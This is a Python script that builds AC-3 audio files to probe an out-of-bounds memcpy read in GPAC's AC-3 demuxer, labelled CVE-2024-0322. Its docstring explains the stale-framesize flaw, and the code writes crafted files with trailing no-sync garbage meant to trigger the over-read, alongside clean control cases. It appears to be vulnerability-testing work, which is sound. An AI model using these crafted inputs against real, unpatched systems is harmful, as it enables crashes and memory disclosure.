#!/usr/bin/env python3
"""Generate AC-3 elementary streams that probe the ac3dmx_process memcpy
invariant of gpac.cve-2024-0322.

ac3dmx_process emits a frame with
    memcpy(output, sync, ctx->hdr.framesize)   with sync = start + sync_pos
guarded on the base build only by remain >= framesize.  The source range
[sync, sync+framesize) must lie inside the buffer [start, start+remain), i.e.
    sync_pos + framesize <= remain.
At end of stream (pck == NULL) the gather/break block that would otherwise
drop the trailing bytes is skipped when framesize != 0, so a trailing region
with no 0x0B77 sync word leaves AC3_FindSyncCodeBS failing: gf_ac3_parser_bs
returns GF_FALSE WITHOUT clearing ctx->hdr, so framesize keeps the previous
frame's (stale) value, sync_pos is left at the end of the window
(sync_pos == remain), and the stale framesize passes remain >= framesize.
The memcpy then reads framesize bytes from the end of the buffer.

The cases vary the trailing region after a run of valid frames: its length
TB relative to the last frame's framesize F, and whether it contains a sync
word.  Real AC-3 frames are taken from a source .ac3 so the header fields and
framesize are valid.  Garbage never contains 0x0B77.

Usage: ac3remain_make_cases.py SRC_AC3 OUTDIR
"""
import os
import sys

SZ0 = [64,80,96,112,128,160,192,224,256,320,384,448,512,640,768,896,1024,1152,1280]
SZ1 = [69,87,104,121,139,174,208,243,278,348,417,487,557,696,835,975,1114,1253,1393]
SZ2 = [96,120,144,168,192,240,288,336,384,480,576,672,768,960,1152,1344,1536,1728,1920]


def framesize(frame):
    if len(frame) < 5 or frame[0] != 0x0B or frame[1] != 0x77:
        return None
    b4 = frame[4]
    fscod = (b4 >> 6) & 0x3
    frmsizecod = b4 & 0x3F
    if frmsizecod >= 38:
        return None
    i = frmsizecod // 2
    if fscod == 0:
        return SZ0[i] * 2
    if fscod == 1:
        return (SZ1[i] + (frmsizecod & 1)) * 2
    if fscod == 2:
        return SZ2[i] * 2
    return None


def frames(data):
    out = []
    i, n = 0, len(data)
    while i + 5 <= n:
        if data[i] == 0x0B and data[i + 1] == 0x77:
            fs = framesize(data[i:i + 5])
            if fs and i + fs <= n:
                out.append((i, fs))
                i += fs
                continue
        i += 1
    return out


_G = bytes([0x55, 0xAA, 0x12, 0x34, 0x7E, 0x01, 0x02, 0x03])


def garb(n):
    g = (_G * (n // len(_G) + 1))[:n]
    for k in range(len(g) - 1):
        assert not (g[k] == 0x0B and g[k + 1] == 0x77)
    return g


def main():
    src, outdir = sys.argv[1], sys.argv[2]
    os.makedirs(outdir, exist_ok=True)
    data = open(src, "rb").read()
    fr = frames(data)
    if len(fr) < 3:
        sys.exit("source has too few frames: %d" % len(fr))
    o0, F = fr[0]
    frame = data[o0:o0 + F]                       # one valid frame, size F
    three = b"".join(data[o:o + f] for o, f in fr[:3])
    cases = {}

    # A. well-formed: no trailing region (expected OK both builds)
    cases["clean_1frame"] = frame
    cases["clean_3frames"] = three

    # B. frames + trailing NO-SYNC region of length TB.
    #    The stale framesize is F.  Over-read candidate when TB >= F (guard
    #    remain>=F passes) and no sync in the tail (finder fails, sync_pos==TB).
    #    TB < F: guard fails on stale F -> no emit (expected OK).
    for TB in (8, F // 2, F - 1, F, F + 1, 2 * F, 5000):
        cases[f"trail_nosync_tb{TB}"] = three + garb(TB)

    # C. frames + trailing region that DOES contain a late sync word with a
    #    valid small header but truncated frame (sync present -> finder
    #    succeeds, fresh framesize, sync_pos < remain).  Tests the same guard
    #    on the leading-garbage form.
    for (G, T) in ((20, F - 16), (200, F - 100)):
        if 0 < T < F:
            cases[f"trail_sync_g{G}_t{T}"] = three + garb(G) + frame[:T]

    # D. frames + trailing incomplete frame (valid sync, partial, no garbage):
    #    finder succeeds, sync_pos 0, remain<F -> guard fails -> OK.
    for T in (8, F - 1):
        cases[f"trail_incomplete_t{T}"] = three + frame[:T]

    # E. neighbouring frame size as the trailing stale value: use a frame of a
    #    different size as the last complete frame, then no-sync tail >= its F.
    alt = None
    for o, f in fr:
        if f != F:
            alt, altF = data[o:o + f], f
            break
    if alt is not None:
        cases[f"trail_nosync_altF{altF}_tb{altF}"] = frame + alt + garb(altF)

    names = []
    for name, blob in sorted(cases.items()):
        p = os.path.join(outdir, name + ".ac3")
        open(p, "wb").write(blob)
        names.append((name, len(blob)))
    print("source %s: %d frames, F=%d" % (src, len(fr), F))
    for name, ln in names:
        print("%-30s %d bytes" % (name, ln))


if __name__ == "__main__":
    main()
